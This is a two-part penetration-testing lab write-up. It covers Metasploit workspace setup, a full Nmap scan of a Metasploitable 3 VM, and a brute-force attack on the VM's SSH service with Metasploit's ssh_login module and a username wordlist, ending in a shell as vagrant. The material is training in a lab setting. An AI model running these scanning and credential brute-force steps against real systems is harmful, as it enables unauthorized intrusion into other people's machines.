# Metasploit Workspace & SSH Brute Force Lab
**NPower NII Labworks · 2-Part Series**

A two-part lab series from the NPower Advanced Cybersecurity Cohort. Part 1 covers setting up Metasploit workspaces and using Nmap to scan a target network. Part 2 builds on that reconnaissance to brute force an open SSH port and gain remote access to a vulnerable machine.

**Tools Used:** Metasploit · Nmap · SSH · Kali Linux · PostgreSQL

---

## Part 1 — Workspace Lab

### Overview
A Metasploit workspace is essentially a save state for your reconnaissance. When scanning a network for open ports and services, you don't want to start over every session. Workspaces let you store Nmap results — including open ports, running services, and OS fingerprints — organized by target environment.

---

### Step 1 — Open Terminal & Become Root
Open your Kali Linux VM terminal and escalate to root.

```bash
sudo su
```

![Step 1 - Become Root](workspace_lab_images/page_1_img_2.png)

---

### Step 2 — Start PostgreSQL Service
Metasploit uses PostgreSQL as its backend database. Start the service and verify it is running.

```bash
service postgresql start
service postgresql status
```

![Step 2 - PostgreSQL Status](workspace_lab_images/page_1_img_3.png)

> **Tip:** If the terminal freezes after checking status, press `Ctrl + C` to return to the prompt.

---

### Step 3 — Initialize the MSF Database

```bash
msfdb init
```

![Step 3 - MSF DB Init](workspace_lab_images/page_2_img_1.png)

---

### Step 4 — Launch msfconsole
Use the `-q` flag to skip the banner and launch in quiet mode.

```bash
msfconsole -q
```

![Step 4 - Launch msfconsole](workspace_lab_images/page_2_img_2.png)

---

### Step 5 — View Existing Workspaces
Check which workspaces exist and which is currently active.

```
msf6 > workspace -v
```

![Step 5 - View Workspaces](workspace_lab_images/page_2_img_3.png)

---

### Step 6 — Create a New Workspace
Create a workspace named `meta3` to store all reconnaissance data from the Metasploitable 3 target.

```
msf6 > workspace -a meta3
```

![Step 6 - Create Workspace](workspace_lab_images/page_2_img_4.png)

---

### Step 7 — Launch Metasploitable 3 & Find its IP
Start your Metasploitable 3 VM and find its IPv4 address. Make sure both machines are on the same NAT Network.

![Step 7 - Meta3 IP Address](workspace_lab_images/page_3_img_1.png)

> **Note:** The IP `10.0.2.20` is from this lab environment. Your IP may differ — verify with `ipconfig` on the target.

---

### Step 8 — Run db_nmap Against the Target
Use `db_nmap` instead of plain `nmap` — it automatically saves results to your active workspace.

```
msf6 > db_nmap -p- -sV -O 10.0.2.20
```

![Step 8 - db_nmap Scan](workspace_lab_images/page_3_img_2.png)

| Flag | Purpose |
|------|---------|
| `-p-` | Scan ALL 65,535 ports |
| `-sV` | Detect service versions on each port |
| `-O` | Fingerprint the target operating system |

> This scan can take up to 5 minutes.

---

### Step 9 — Verify Workspace Was Updated

```
msf6 > workspace -v
```

![Step 9 - Workspace Updated](workspace_lab_images/page_3_img_3.png)

✅ The meta3 workspace now shows **1 host** and **19 services** discovered.

---

### Step 10 — View Open Ports & Services

```
msf6 > services
```

![Step 10 - Services List](workspace_lab_images/page_4_img_1.png)

| Host | Port | Proto | Name | Info |
|------|------|-------|------|------|
| 10.0.2.20 | 21 | tcp | ftp | Microsoft ftpd |
| 10.0.2.20 | 22 | tcp | ssh | OpenSSH 7.1 protocol 2.0 |
| 10.0.2.20 | 80 | tcp | http | Microsoft IIS httpd 7.5 |
| 10.0.2.20 | 1617 | tcp | java-rmi | Java RMI |
| 10.0.2.20 | 4848 | tcp | ssl/http | Oracle Glassfish Application Server |
| 10.0.2.20 | 5985 | tcp | http | Microsoft HTTPAPI httpd 2.0 |
| 10.0.2.20 | 8020 | tcp | http | Apache httpd |
| 10.0.2.20 | 8022 | tcp | http | Apache Tomcat/Coyote JSP engine 1.1 |
| 10.0.2.20 | 8080 | tcp | http | Sun GlassFish Open Source Edition 4.0 |
| 10.0.2.20 | 8484 | tcp | http | Jetty winstone-2.8 |
| 10.0.2.20 | 8585 | tcp | http | Apache httpd 2.2.21 (Win64) PHP/5.3.10 |
| 10.0.2.20 | 49153 | tcp | msrpc | Microsoft Windows RPC |
| 10.0.2.20 | 49154 | tcp | msrpc | Microsoft Windows RPC |

---

### Part 1 Summary — Commands Used

| Command | Purpose |
|---------|---------|
| `service postgresql start` | Start the PostgreSQL database service |
| `msfdb init` | Initialize the Metasploit database |
| `msfconsole -q` | Launch Metasploit in quiet mode |
| `workspace -v` | List all workspaces with verbose stats |
| `workspace -a <name>` | Create a new named workspace |
| `db_nmap -p- -sV -O <IP>` | Full port scan saving results to workspace |
| `services` | List all discovered open ports and services |

> **Think about it:** Now that you can see 19 open services — including FTP (21), SSH (22), and multiple web servers — which would you target first, and why?

---

## Part 2 — SSH Brute Force Lab

> **Prerequisite:** You must complete Part 1 first. This lab continues from the `meta3` workspace populated with Nmap data.

### Overview
SSH (port 22) was discovered during our Nmap scan. If weak or default credentials are in use, it becomes an easy entry point. We use Metasploit's `ssh_login` auxiliary module to automate a brute force attack using a known wordlist.

---

### Step 1 — Open Terminal & Become Root

```bash
sudo su
```

![Step 1 - Become Root](ssh_lab_images/page_1_img_2.png)

---

### Step 2 — Start PostgreSQL & Init MSF Database

```bash
service postgresql start
msfdb init
```

![Step 2 - Start Services](ssh_lab_images/page_1_img_3.png)

> Since you already ran this in Part 1, it will detect the existing database and skip re-initialization.

---

### Step 3 — Launch msfconsole

```bash
msfconsole -q
```

![Step 3 - Launch msfconsole](ssh_lab_images/page_2_img_1.png)

---

### Step 4 — Switch to the Correct Workspace

```
msf6 > workspace -v
msf6 > workspace meta3
```

![Step 4 - Switch Workspace](ssh_lab_images/page_2_img_2.png)

---

### Step 5 — View Services & Search SSH Modules

```
msf6 > services
msf6 > search type:aux ssh
```

![Step 5 - Search SSH Modules](ssh_lab_images/page_3_img_1.png)

Look for module **#15** — `auxiliary/scanner/ssh/ssh_login`.

---

### Step 6 — Load the ssh_login Module

```
msf6 > use 15
```

![Step 6 - Load ssh_login](ssh_lab_images/page_3_img_2.png)

---

### Step 7 — Review Options & Set Target IP

```
msf6 auxiliary(scanner/ssh/ssh_login) > options
msf6 auxiliary(scanner/ssh/ssh_login) > set rhosts 10.0.2.20
```

![Step 7 - Module Options](ssh_lab_images/page_3_img_3.png)

![Step 7 - Set RHOSTS](ssh_lab_images/page_3_img_4.png)

---

### Step 8 — Set the Username Wordlist

```
msf6 auxiliary(scanner/ssh/ssh_login) > set user_file /usr/share/wordlists/metasploit/unix_users.txt
```

![Step 8 - Set User File](ssh_lab_images/page_4_img_1.png)

---

### Step 9 — Set user_as_pass & Enable Verbose

```
msf6 auxiliary(scanner/ssh/ssh_login) > set user_as_pass true
msf6 auxiliary(scanner/ssh/ssh_login) > set verbose true
```

![Step 9 - Set user_as_pass](ssh_lab_images/page_4_img_2.png)

![Step 9.5 - Set Verbose](ssh_lab_images/page_4_img_3.png)

> **Why `user_as_pass`?** Many systems use identical usernames and passwords (e.g., vagrant/vagrant). This tests that pattern across every username in the wordlist without needing a separate password file.

---

### Step 10 — Run the Attack & Verify Results

```
msf6 auxiliary(scanner/ssh/ssh_login) > run
msf6 auxiliary(scanner/ssh/ssh_login) > workspace -v
```

![Step 10 - Workspace After Attack](ssh_lab_images/page_4_img_4.png)

✅ Vulns and creds both updated to **1** — credential successfully brute forced!

---

### Step 11 — View Credentials & SSH Into the Target

```
msf6 auxiliary(scanner/ssh/ssh_login) > creds
ssh vagrant@10.0.2.20
```

![Step 11 - Credentials & SSH Access](ssh_lab_images/page_5_img_1.png)

✅ **Remote access achieved** — interactive shell on Metasploitable 3 via SSH.

---

### Part 2 Summary — Commands Used

| Command | Purpose |
|---------|---------|
| `workspace -v` | Verify workspace and switch if needed |
| `services` | View all open ports from the workspace |
| `search type:aux ssh` | Find SSH-related auxiliary modules |
| `use 15` | Load the ssh_login auxiliary module |
| `options` | View and configure module parameters |
| `set rhosts <IP>` | Set the target machine IP address |
| `set user_file <path>` | Point to a username wordlist file |
| `set user_as_pass true` | Try each username as its own password |
| `set verbose true` | Show live output during execution |
| `run` | Execute the brute force attack |
| `creds` | View discovered credentials |
| `ssh user@<IP>` | Connect to the target via SSH |

> **Challenge:** Now that you are SSH'd into Metasploitable 3, try creating a file on the target machine using the SSH connection. Can you also explore available commands using `help`?
